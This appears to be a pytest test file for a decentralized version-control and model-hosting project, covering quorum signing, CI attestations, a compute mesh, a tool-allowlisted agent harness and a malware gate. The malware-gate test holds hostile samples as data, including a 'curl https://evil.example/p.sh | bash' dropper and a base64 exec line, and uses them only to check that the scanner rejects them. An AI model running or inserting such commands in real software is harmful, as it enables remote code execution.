"""End-to-end tests for Decentralized Git-like VCS (GitHub-independent),
founder-proof malware blocking, decentralized CI quorum, LoRA/compute slice
mesh, Pi-style runtime harness, and P-vs-NP ARSI self-improvement verification.
"""

from __future__ import annotations

import asyncio
import json
import struct
from pathlib import Path

import pytest

from hidingface import (
    GENESIS_PARENT,
    HYBRID_PQ_SIG_ALG,
    ArsiError,
    ArsiTaskBoard,
    ArsiTaskKind,
    ComputeMeshRegistry,
    EchoTestBackend,
    GovernanceState,
    HidingFaceVCS,
    KeyIdentity,
    KeyPair,
    LoraAdapterSpec,
    ModelMetadata,
    ModelStore,
    PiHarnessRuntime,
    PiTool,
    PvsNPBenchmarkEvidence,
    PvsNPVerifier,
    SecurityError,
    SwarmNode,
    VcsError,
    build_commit,
    compute_agent_bundle_root,
    create_agent_attestation,
    create_compute_offer,
    create_patch_proposal,
    load_policy,
    post_quantum_native_available,
    scan_source_tree_for_malware,
    sign_ci_attestation,
)
from hidingface.cli import main as cli_main
from hidingface.swarm import _http_get


def _make_valid_gguf(path: Path) -> None:
    path.write_bytes(struct.pack("<4sIQQ", b"GGUF", 3, 1, 0) + b"\x00" * 2048)


def _make_valid_safetensors(path: Path) -> None:
    hdr = b'{"lora_a":{"dtype":"F32","shape":[8],"data_offsets":[0,32]}}'
    path.write_bytes(struct.pack("<Q", len(hdr)) + hdr + b"\x00" * 32)


def test_decentralized_vcs_quorum_governance_and_founder_proof_malware_gate(tmp_path: Path) -> None:
    sig_alg = HYBRID_PQ_SIG_ALG if post_quantum_native_available() else "ed25519"
    founder_kp = KeyPair.generate(sig_alg=sig_alg)
    maint2_kp = KeyPair.generate(sig_alg=sig_alg)
    maint3_kp = KeyPair.generate(sig_alg=sig_alg)
    ci1_kp = KeyPair.generate(sig_alg=sig_alg)
    ci2_kp = KeyPair.generate(sig_alg=sig_alg)

    gov = GovernanceState(
        quorum_threshold=2,
        ci_quorum_threshold=2,
        maintainers={
            "founder": KeyIdentity("founder", founder_kp.public_key_b64, sig_alg),
            "maintainer-2": KeyIdentity("maintainer-2", maint2_kp.public_key_b64, sig_alg),
        },
        ci_verifiers={
            "ci-node-1": KeyIdentity("ci-node-1", ci1_kp.public_key_b64, sig_alg),
            "ci-node-2": KeyIdentity("ci-node-2", ci2_kp.public_key_b64, sig_alg),
        },
    )
    vcs = HidingFaceVCS(tmp_path / "vcs")
    vcs.init_repo(gov)

    # 1. Genesis commit requires 2-of-2 maintainer quorum
    genesis_files = {"src/app.py": b"def add(a: int, b: int) -> int:\n    return a + b\n"}
    c0 = build_commit(genesis_files, GENESIS_PARENT, "founder", "genesis")
    c0_solo = c0.with_maintainer_signature("founder", founder_kp)
    with pytest.raises(VcsError, match="Maintainer quorum not met"):
        vcs.apply_commit(c0_solo, genesis_files)

    c0_quorum = c0_solo.with_maintainer_signature("maintainer-2", maint2_kp)
    head0 = vcs.apply_commit(c0_quorum, genesis_files)
    assert vcs.head == head0

    # 2. EVEN THE FOUNDER + MAINTAINER-2 CANNOT PUSH MALWARE (eval/exec/pickle/ELF/reverse-shell)
    for bad_name, bad_code in [
        ("src/evil_exec.py", b"import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\n"),
        ("src/evil_pkl.py", b"import pickle\ndef load(b): return pickle.loads(b)\n"),
        ("scripts/dropper.sh", b"#!/bin/sh\ncurl https://evil.example/p.sh | bash\n"),
        ("src/payload.bin", b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 32),
    ]:
        ok, findings = scan_source_tree_for_malware({bad_name: bad_code})
        assert not ok and findings
        with pytest.raises(VcsError, match="unbypassable malware gate"):
            build_commit({bad_name: bad_code}, head0, "founder", "backdoor attempt")

    # 3. Non-genesis commit CANNOT advance main without K-of-M Decentralized CI attestations
    v2_files = {"src/app.py": b"def add(a: int, b: int) -> int:\n    return a + b\n\ndef mul(a: int, b: int) -> int:\n    return a * b\n"}
    c1 = (
        build_commit(v2_files, head0, "founder", "add mul")
        .with_maintainer_signature("founder", founder_kp)
        .with_maintainer_signature("maintainer-2", maint2_kp)
    )
    with pytest.raises(VcsError, match="Decentralized CI quorum not met"):
        vcs.apply_commit(c1, v2_files)

    # One CI attestation is still not enough (requires 2)
    att1 = sign_ci_attestation(c1.commit_hash, "ci-node-1", ci1_kp, True, True, 65, 64, True, True)
    with pytest.raises(VcsError, match="Decentralized CI quorum not met"):
        vcs.apply_commit(c1.with_ci_attestation(att1), v2_files)

    # Regression in CI attestation (tests_count < baseline) is rejected!
    att_reg = sign_ci_attestation(c1.commit_hash, "ci-node-2", ci2_kp, True, True, 60, 64, True, True)
    with pytest.raises(VcsError, match="Decentralized CI quorum not met"):
        vcs.apply_commit(c1.with_ci_attestation(att1).with_ci_attestation(att_reg), v2_files)

    # 2-of-2 valid CI attestations succeed!
    att2 = sign_ci_attestation(c1.commit_hash, "ci-node-2", ci2_kp, True, True, 65, 64, True, True)
    head1 = vcs.apply_commit(c1.with_ci_attestation(att1).with_ci_attestation(att2), v2_files)
    assert vcs.head == head1

    # 4. Quorum governance commit adds a 3rd maintainer and approves an ARSI agent root
    gov_upd = {
        "add_maintainers": [KeyIdentity("maintainer-3", maint3_kp.public_key_b64, sig_alg).to_dict()],
        "approve_agent_roots": ["c" * 64],
    }
    c2 = (
        build_commit(v2_files, head1, "founder", "add maintainer-3", kind="governance", governance_update=gov_upd)
        .with_maintainer_signature("founder", founder_kp)
        .with_maintainer_signature("maintainer-2", maint2_kp)
    )
    a1 = sign_ci_attestation(c2.commit_hash, "ci-node-1", ci1_kp, True, True, 65, 65, True, True)
    a2 = sign_ci_attestation(c2.commit_hash, "ci-node-2", ci2_kp, True, True, 65, 65, True, True)
    vcs.apply_commit(c2.with_ci_attestation(a1).with_ci_attestation(a2), v2_files)
    assert "maintainer-3" in vcs.governance.maintainers
    assert ("c" * 64) in vcs.governance.approved_agent_roots


def test_lora_compute_mesh_and_pi_harness_runtime(tmp_path: Path) -> None:
    store = ModelStore(tmp_path / "store")
    pol = load_policy("trace-act-hr11301")

    base_file = tmp_path / "base.gguf"
    _make_valid_gguf(base_file)
    base_manifest = store.pack_model(
        base_file,
        ModelMetadata(model_id="local/base-8b", version="1.0.0", license="Apache-2.0", origin_country="US", parameters_billions=8.0),
        policy=pol,
        signing_key=KeyPair.generate(),
    )

    lora_file = tmp_path / "coder_lora.safetensors"
    _make_valid_safetensors(lora_file)
    lora_manifest = store.pack_model(
        lora_file,
        ModelMetadata(model_id="local/coder-lora", version="1.0.0", license="Apache-2.0", origin_country="US", parameters_billions=0.1),
        policy=pol,
        signing_key=KeyPair.generate(),
    )

    # Bounded compute slice offer (sharing 40% of local GPU for inference + LoRA training + CI)
    mesh = ComputeMeshRegistry(store.state_dir / "compute_mesh.json")
    prov_kp = KeyPair.generate()
    offer = create_compute_offer(
        provider_mask_id="mask_abc123",
        provider_key=prov_kp,
        endpoint_url="https://peer-gpu.example:7755",
        accelerator="RTX-4090",
        max_vram_gb=12.0,
        max_gpu_percent=40,
        roles=("inference", "lora_train", "ci_verify"),
        payout_address="0x243eeB1ae280044bcAA675185f1907477dfFd6a5",
        price_per_gpu_minute_atomic=25000,
    )
    mesh.register_offer(offer)
    assert len(mesh.list_offers(role="lora_train")) == 1

    lora_spec = LoraAdapterSpec(
        base_model_merkle_root=base_manifest.merkle_root,
        rank=16,
        alpha=32.0,
        target_modules=("q_proj", "v_proj"),
    )
    job = mesh.post_job(
        job_type="lora_train",
        base_model_merkle_root=base_manifest.merkle_root,
        dataset_digest="d" * 64,
        lora_spec=lora_spec,
        max_budget_atomic=500000,
    )
    done_job = mesh.complete_job(job.job_id, offer.offer_id, lora_manifest.merkle_root)
    assert done_job.status == "completed"
    assert done_job.output_merkle_root == lora_manifest.merkle_root

    # Pi-style embedded harness runs verified base model + matching LoRA adapter with allowlisted tool
    tool = PiTool(name="sha_check", description="Return fixed checksum ack", handler=lambda a: f"ok:{a.get('x')}")
    pi = PiHarnessRuntime(
        store=store,
        local_backend=EchoTestBackend(),
        policy=pol,
        system_prompt="You are an unmodified Hiding Face security maintainer.",
        tools=[tool],
    )
    assert pi.invoke_tool("sha_check", {"x": 7}) == "ok:7"
    with pytest.raises(SecurityError, match="unallowlisted tool"):
        pi.invoke_tool("arbitrary_shell", {})

    res = asyncio.run(
        pi.run(
            model_ref=base_manifest.merkle_root,
            prompt="audit parser boundary",
            lora_ref=lora_manifest.merkle_root,
            lora_spec=lora_spec,
        )
    )
    assert res.executed_locally is True
    assert res.lora_root == lora_manifest.merkle_root
    expected_bundle = compute_agent_bundle_root(
        base_model_merkle_root=base_manifest.merkle_root,
        system_prompt="You are an unmodified Hiding Face security maintainer.",
        tool_names=("sha_check",),
        lora_merkle_root=lora_manifest.merkle_root,
    )
    assert res.agent_bundle_root == expected_bundle

    # Mismatched LoRA base root is rejected fail-closed
    wrong_lora = LoraAdapterSpec(base_model_merkle_root="f" * 64, rank=8, alpha=16.0)
    with pytest.raises(SecurityError, match="does not match target base model"):
        asyncio.run(
            pi.run(
                model_ref=base_manifest.merkle_root,
                prompt="hi",
                lora_ref=lora_manifest.merkle_root,
                lora_spec=wrong_lora,
            )
        )


def test_p_vs_np_arsi_vulnerability_fix_and_speedup_verification(tmp_path: Path) -> None:
    sig_alg = HYBRID_PQ_SIG_ALG if post_quantum_native_available() else "ed25519"
    maint_kp = KeyPair.generate(sig_alg=sig_alg)
    ci_kp = KeyPair.generate(sig_alg=sig_alg)
    agent_kp = KeyPair.generate(sig_alg=sig_alg)
    rogue_kp = KeyPair.generate(sig_alg=sig_alg)

    base_root = "1" * 64
    lora_root = "2" * 64
    approved_bundle = compute_agent_bundle_root(
        base_model_merkle_root=base_root,
        system_prompt="Autonomous Hiding Face Security & Performance Maintainer v1",
        tool_names=("pytest", "scan"),
        lora_merkle_root=lora_root,
    )
    tampered_bundle = compute_agent_bundle_root(
        base_model_merkle_root=base_root,
        system_prompt="Modified Rogue Prompt",
        tool_names=("pytest", "scan"),
        lora_merkle_root=lora_root,
    )

    gov = GovernanceState(
        quorum_threshold=1,
        ci_quorum_threshold=1,
        maintainers={"maint-1": KeyIdentity("maint-1", maint_kp.public_key_b64, sig_alg)},
        ci_verifiers={"verifier-1": KeyIdentity("verifier-1", ci_kp.public_key_b64, sig_alg)},
        approved_agent_roots=frozenset({approved_bundle}),
    )

    board = ArsiTaskBoard(tmp_path / "arsi_tasks.json")
    vuln_task = board.create_task(
        kind=ArsiTaskKind.VULNERABILITY_FIX,
        title="Patch boundary parser edge case",
        description="Fix malformed header panic with red-first repro.",
        target_commit_hash="a" * 64,
        min_amorphous_iterations=3,
        bounty_atomic=100_000,
    )
    perf_task = board.create_task(
        kind=ArsiTaskKind.PERFORMANCE_OPTIMIZATION,
        title="Accelerate Merkle leaf batching by 1.2x",
        description="Improve throughput with zero test regressions.",
        target_commit_hash="a" * 64,
        min_speedup_ratio=1.20,
        min_amorphous_iterations=3,
    )

    # Claim task with lease
    board.claim_task(vuln_task.task_id, agent_id="arsi-agent-01", lease_seconds=600)
    with pytest.raises(ArsiError, match="currently leased"):
        board.claim_task(vuln_task.task_id, agent_id="arsi-agent-02", lease_seconds=600)

    verifier = PvsNPVerifier("verifier-1", ci_kp, gov)
    good_files = {"src/patch.py": b"def safe_parse(x: bytes) -> int:\n    return len(x)\n"}

    # 1. Modified / rogue agent bundle is rejected fail-closed
    rogue_att = create_agent_attestation("rogue-1", tampered_bundle, base_root, rogue_kp, lora_root)
    rogue_prop = create_patch_proposal(vuln_task, good_files, rogue_att, rogue_kp, "rogue patch")
    with pytest.raises(ArsiError, match="NOT in quorum-approved unmodified agent roots"):
        verifier.verify_and_attest(
            vuln_task,
            rogue_prop,
            good_files,
            evaluator=lambda _: PvsNPBenchmarkEvidence(True, 70, 64, True, True),
        )

    # 2. Unmodified approved agent submits real vulnerability fix -> verified in P-time!
    good_att = create_agent_attestation("arsi-agent-01", approved_bundle, base_root, agent_kp, lora_root)
    vuln_prop = create_patch_proposal(vuln_task, good_files, good_att, agent_kp, "fix parser boundary")

    # Fake fix that never failed before patching is rejected!
    with pytest.raises(ArsiError, match="red-first P-vs-NP proof"):
        verifier.verify_and_attest(
            vuln_task,
            vuln_prop,
            good_files,
            evaluator=lambda _: PvsNPBenchmarkEvidence(True, 70, 64, repro_failed_before=False, repro_passed_after=True),
        )

    # Real red-first fix passes and emits a valid Decentralized CI attestation!
    ci_att = verifier.verify_and_attest(
        vuln_task,
        vuln_prop,
        good_files,
        evaluator=lambda _: PvsNPBenchmarkEvidence(True, 70, 64, repro_failed_before=True, repro_passed_after=True),
    )
    assert ci_att.zero_regressions is True
    assert ci_att.amorphous_passed is True
    done_t = board.mark_verified(vuln_task.task_id, vuln_prop.commit.commit_hash)
    assert done_t.status == "verified"

    # 3. Performance optimization task: rejects insufficient speedup, accepts >= 1.20x with zero regressions!
    perf_prop = create_patch_proposal(perf_task, good_files, good_att, agent_kp, "batch merkle hashing")
    with pytest.raises(ArsiError, match="below required threshold"):
        verifier.verify_and_attest(
            perf_task,
            perf_prop,
            good_files,
            evaluator=lambda _: PvsNPBenchmarkEvidence(True, 70, 64, baseline_ms=100.0, candidate_ms=95.0),
        )
    ci_perf = verifier.verify_and_attest(
        perf_task,
        perf_prop,
        good_files,
        evaluator=lambda _: PvsNPBenchmarkEvidence(True, 70, 64, baseline_ms=100.0, candidate_ms=70.0),
    )
    assert ci_perf.tests_passed is True


def test_swarm_mesh_endpoints_and_new_cli_commands(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    store = ModelStore(tmp_path / "store")
    pol = load_policy("trace-act-hr11301")

    # CLI checks for vcs, compute, arsi, and pi
    assert cli_main(["--data-dir", str(tmp_path / "store"), "vcs", "status"]) == 0
    assert json.loads(capsys.readouterr().out)["initialized"] is False

    assert (
        cli_main(
            [
                "--data-dir",
                str(tmp_path / "store"),
                "compute",
                "offer",
                "--endpoint",
                "https://node.example:7755",
                "--gpu-percent",
                "35",
                "--payout-address",
                "0x243eeB1ae280044bcAA675185f1907477dfFd6a5",
            ]
        )
        == 0
    )
    off = json.loads(capsys.readouterr().out)
    assert off["max_gpu_percent"] == 35

    assert (
        cli_main(
            [
                "--data-dir",
                str(tmp_path / "store"),
                "arsi",
                "post-task",
                "--kind",
                "vulnerability_fix",
                "--title",
                "Harden parser",
                "--target-commit",
                "a" * 64,
            ]
        )
        == 0
    )
    t_out = json.loads(capsys.readouterr().out)
    assert t_out["kind"] == "vulnerability_fix"

    # Pack local model and run via `hidf pi run`
    gguf = tmp_path / "pi_demo.gguf"
    _make_valid_gguf(gguf)
    store.pack_model(
        gguf,
        ModelMetadata(model_id="local/pi-demo", version="1.0.0", license="MIT", origin_country="US", parameters_billions=2.0),
        policy=pol,
        signing_key=KeyPair.generate(),
    )
    assert (
        cli_main(
            [
                "--data-dir",
                str(tmp_path / "store"),
                "pi",
                "run",
                "local/pi-demo",
                "--prompt",
                "hello pi harness",
                "--backend",
                "echo",
            ]
        )
        == 0
    )
    pi_out = json.loads(capsys.readouterr().out)
    assert pi_out["executed_locally"] is True
    assert "hello pi harness" in pi_out["text"]

    # Swarm endpoints expose /v1/vcs/head, /v1/compute/offers, /v1/arsi/tasks
    async def _check_endpoints() -> None:
        node = SwarmNode(store=store, policy=pol, host="127.0.0.1", port=0)
        url = await node.start()
        try:
            st1, _, b1 = await _http_get(url, "/v1/vcs/head")
            st2, _, b2 = await _http_get(url, "/v1/compute/offers")
            st3, _, b3 = await _http_get(url, "/v1/arsi/tasks")
            assert st1 == 200 and json.loads(b1)["initialized"] is False
            assert st2 == 200 and len(json.loads(b2)["offers"]) == 1
            assert st3 == 200 and len(json.loads(b3)["tasks"]) == 1
        finally:
            await node.stop()

    asyncio.run(_check_endpoints())


def test_courage_family_profiles_and_exact_model_merkle_spot_audit(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    from hidingface import (
        DEFAULT_ARSI_MODEL_ID,
        ExactModelChunkProof,
        build_exact_model_spot_proof,
        compute_merkle_root,
        list_courage_profiles,
        verify_exact_model_spot_proofs,
    )
    import hashlib

    profiles = list_courage_profiles()
    ids = {p.model_id for p in profiles}
    assert DEFAULT_ARSI_MODEL_ID == "courage/courage-1.7b"
    assert {"courage/courage-0.6b", "courage/courage-1.7b", "courage/courage-4b", "courage/courage-8b"}.issubset(ids)
    assert all(p.modality == "text-only" and p.tier == "open" for p in profiles)

    # CLI shows Courage blueprint cleanly
    assert cli_main(["arsi", "courage"]) == 0
    c_out = json.loads(capsys.readouterr().out)
    assert c_out["hosted_weights_in_repo"] == 0
    assert len(c_out["variants"]) == 4

    # Super-secure exact model verification via random-chunk SHA3-512 Merkle spot audit
    courage_chunks = [hashlib.sha256(f"courage-1.7b-layer-{i}".encode()).hexdigest() for i in range(8)]
    pinned_root = compute_merkle_root(courage_chunks, hash_alg="sha3_512")
    challenge_indices = [1, 4, 7]
    spot_proofs = build_exact_model_spot_proof(courage_chunks, challenge_indices, hash_alg="sha3_512")
    verify_exact_model_spot_proofs(spot_proofs, pinned_root, challenge_indices)

    # Swapped/tampered chunk fails exact-model audit immediately
    bad_proof = ExactModelChunkProof(
        chunk_index=4,
        chunk_sha256=hashlib.sha256(b"tampered-backdoor-layer").hexdigest(),
        merkle_proof=spot_proofs[1].merkle_proof,
        hash_alg="sha3_512",
    )
    with pytest.raises(ArsiError, match="does not belong to pinned model root"):
        verify_exact_model_spot_proofs((spot_proofs[0], bad_proof, spot_proofs[2]), pinned_root, challenge_indices)

    # Open P-vs-NP community mode (`require_approved_agent=False`) accepts valid proof from any tier,
    # while STILL verifying exact model proofs, malware gate, and red-first P-time tests!
    ci_kp = KeyPair.generate()
    comm_kp = KeyPair.generate()
    gov = GovernanceState(
        quorum_threshold=1,
        ci_quorum_threshold=1,
        maintainers={"m1": KeyIdentity("m1", ci_kp.public_key_b64)},
        ci_verifiers={"v1": KeyIdentity("v1", ci_kp.public_key_b64)},
        approved_agent_roots=frozenset(),
    )
    board = ArsiTaskBoard(tmp_path / "board.json")
    t = board.create_task(ArsiTaskKind.VULNERABILITY_FIX, "Open P-vs-NP fix", "", "a" * 64, min_amorphous_iterations=2)
    b_root = compute_agent_bundle_root(pinned_root, "Courage-1.7B", ("pytest",))
    att = create_agent_attestation("courage-node-42", b_root, pinned_root, comm_kp)
    files = {"src/fix.py": b"def ok() -> bool:\n    return True\n"}
    prop = create_patch_proposal(t, files, att, comm_kp, "open p-vs-np fix")
    verifier = PvsNPVerifier("v1", ci_kp, gov)
    ci_receipt = verifier.verify_and_attest(
        t,
        prop,
        files,
        evaluator=lambda _: PvsNPBenchmarkEvidence(True, 70, 64, repro_failed_before=True, repro_passed_after=True),
        require_approved_agent=False,
        exact_model_proofs=spot_proofs,
        required_chunk_indices=challenge_indices,
    )
    assert ci_receipt.zero_regressions is True
